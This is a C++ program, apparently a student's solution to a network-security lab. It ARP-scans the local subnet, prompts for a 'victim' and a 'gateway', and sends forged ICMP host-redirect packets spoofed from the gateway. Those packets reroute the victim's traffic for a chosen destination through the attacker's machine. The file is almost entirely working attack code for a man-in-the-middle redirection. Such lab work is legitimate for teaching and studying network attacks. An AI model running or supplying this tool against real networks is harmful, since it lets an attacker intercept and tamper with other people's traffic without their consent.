#include <iostream>
#include <vector>
#include <cstring>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <net/if.h>
#include <sys/ioctl.h>
#include <netpacket/packet.h>
#include <netinet/ether.h>
#include <netinet/if_ether.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>

using namespace std;

#define BUFFER_SIZE 42

struct Device {
    string ip;
    uint8_t mac[6];
};

// checksum
unsigned short checksum(void *b, int len) {
    unsigned short *buf = (unsigned short *)b;
    unsigned int sum = 0;
    for (; len > 1; len -= 2)
        sum += *buf++;
    if (len == 1)
        sum += *(unsigned char *)buf;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

uint32_t get_my_ip(int sock, const char *iface) {
    struct ifreq ifr{};
    strcpy(ifr.ifr_name, iface);
    ioctl(sock, SIOCGIFADDR, &ifr);
    return ((struct sockaddr_in *)&ifr.ifr_addr)->sin_addr.s_addr;
}

void get_my_mac(int sock, const char *iface, uint8_t *mac) {
    struct ifreq ifr{};
    strcpy(ifr.ifr_name, iface);
    ioctl(sock, SIOCGIFHWADDR, &ifr);
    memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
}

int main(int argc, char *argv[]) {

    if (argc != 3) {
        cout << "Usage: ./icmp_redirect <address> <interface>\n";
        return -1;
    }

    char *target_addr = argv[1]; // ⭐ destination IP（重點）
    const char *iface = argv[2];

    // ===== Task1: ARP scan =====
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));

    uint8_t my_mac[6];
    uint32_t my_ip = get_my_ip(sock, iface);
    get_my_mac(sock, iface, my_mac);

    vector<Device> devices;

    uint8_t buffer[BUFFER_SIZE];
    memset(buffer, 0, BUFFER_SIZE);

    struct ether_header *eth = (struct ether_header *)buffer;
    struct ether_arp *arp = (struct ether_arp *)(buffer + sizeof(ether_header));

    memset(eth->ether_dhost, 0xff, 6);
    memcpy(eth->ether_shost, my_mac, 6);
    eth->ether_type = htons(ETHERTYPE_ARP);

    arp->ea_hdr.ar_hrd = htons(ARPHRD_ETHER);
    arp->ea_hdr.ar_pro = htons(ETHERTYPE_IP);
    arp->ea_hdr.ar_hln = 6;
    arp->ea_hdr.ar_pln = 4;
    arp->ea_hdr.ar_op = htons(ARPOP_REQUEST);

    memcpy(arp->arp_sha, my_mac, 6);
    memcpy(arp->arp_spa, &my_ip, 4);

    sockaddr_ll device{};
    device.sll_ifindex = if_nametoindex(iface);
    device.sll_family = AF_PACKET;

    cout << "[+] Scanning...\n";

    for (int i = 1; i < 255; i++) {
        uint32_t base = ntohl(my_ip) & 0xFFFFFF00;  
        uint32_t target = htonl(base | i);
        memcpy(arp->arp_tpa, &target, 4);

        sendto(sock, buffer, BUFFER_SIZE, 0,
               (sockaddr *)&device, sizeof(device));
    }

    fd_set fds;
    struct timeval tv{};
    tv.tv_sec = 3;

    while (true) {
        FD_ZERO(&fds);
        FD_SET(sock, &fds);

        int ret = select(sock + 1, &fds, NULL, NULL, &tv);
        if (ret <= 0) break;

        uint8_t recv_buf[65536];
        int len = recv(sock, recv_buf, sizeof(recv_buf), 0);

        struct ether_header *reth = (struct ether_header *)recv_buf;

        if (ntohs(reth->ether_type) == ETHERTYPE_ARP) {

            struct ether_arp *rarp =
                (struct ether_arp *)(recv_buf + sizeof(ether_header));

            if (ntohs(rarp->ea_hdr.ar_op) == ARPOP_REPLY) {

                char ip[INET_ADDRSTRLEN];
                inet_ntop(AF_INET, rarp->arp_spa, ip, sizeof(ip));

                if (strcmp(ip, inet_ntoa(*(in_addr*)&my_ip)) == 0)
                    continue;

                Device d;
                d.ip = ip;
                memcpy(d.mac, rarp->arp_sha, 6);

                devices.push_back(d);
            }
        }
    }

    cout << "\nDevices:\n";
    for (int i = 0; i < devices.size(); i++) {
        cout << "[" << i << "] " << devices[i].ip << endl;
    }

    int v, g;
    cout << "Select victim: ";
    cin >> v;

    cout << "Select gateway: ";
    cin >> g;

    string victim_ip = devices[v].ip;
    string gateway_ip = devices[g].ip;
    string attacker_ip = inet_ntoa(*(in_addr*)&my_ip);

    cout << "[+] Victim: " << victim_ip << endl;
    cout << "[+] Gateway: " << gateway_ip << endl;

    // ===== Task2: ICMP redirect =====
    int raw = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    int one=1;
    setsockopt(raw, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));

    char packet[1024];
    memset(packet, 0, sizeof(packet));

    // ================= OUTER IP =================
    struct iphdr *ip = (struct iphdr *)packet;
    ip->ihl = 5;
    ip->version = 4;
    ip->ttl = 64;
    ip->protocol = IPPROTO_ICMP;
    ip->saddr = inet_addr(gateway_ip.c_str());
    ip->daddr = inet_addr(victim_ip.c_str());

    // ================= ICMP =================
    struct icmphdr *icmp =
        (struct icmphdr *)(packet + sizeof(struct iphdr));

    icmp->type = 5;   // Redirect
    icmp->code = 1;   // host redirect
    icmp->un.gateway = inet_addr(attacker_ip.c_str());
    icmp->checksum = 0;

    // ================= INNER IP =================
    struct iphdr *inner_ip =
        (struct iphdr *)(packet + sizeof(struct iphdr) + sizeof(struct icmphdr));

    inner_ip->ihl = 5;
    inner_ip->version = 4;
    inner_ip->ttl = 64;
    inner_ip->protocol = IPPROTO_ICMP;   // ⭐ 改成 ICMP（關鍵）
    inner_ip->saddr = inet_addr(victim_ip.c_str());
    inner_ip->daddr = inet_addr(target_addr);
    inner_ip->tot_len = htons(sizeof(struct iphdr) + sizeof(struct icmphdr));

    // ================= INNER ICMP (Echo Reply) =================
    struct icmphdr *inner_icmp =
        (struct icmphdr *)(inner_ip + 1);

    inner_icmp->type = 0;  // echo reply
    inner_icmp->code = 0;
    inner_icmp->checksum = 0xffff;   // ⭐ 直接照 hint
    inner_icmp->un.echo.id = 0;
    inner_icmp->un.echo.sequence = 0;

    // ================= CHECKSUMS =================

    // inner IP checksum
    inner_ip->check = 0;
    inner_ip->check = checksum((unsigned short *)inner_ip, sizeof(struct iphdr));

    // ICMP redirect checksum
    int icmp_len =
        sizeof(struct icmphdr) + sizeof(struct iphdr) + sizeof(struct icmphdr);

    icmp->checksum = checksum((unsigned short *)icmp, icmp_len);

    // outer IP total length
    int total_len =
        sizeof(struct iphdr) + icmp_len;

    ip->tot_len = htons(total_len);

    // outer IP checksum
    ip->check = 0;
    ip->check = checksum((unsigned short *)ip, sizeof(struct iphdr));

    // ================= SEND =================
    sockaddr_in dest{};
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = inet_addr(victim_ip.c_str());

    cout << "[+] Sending ICMP redirect...\n";

    for (int i = 0; i < 5; i++) {
        sendto(raw, packet, total_len, 0,
               (sockaddr *)&dest, sizeof(dest));
        cout << "[+] Sent " << i + 1 << endl;
        sleep(1);
    }

    close(sock);
    close(raw);
}
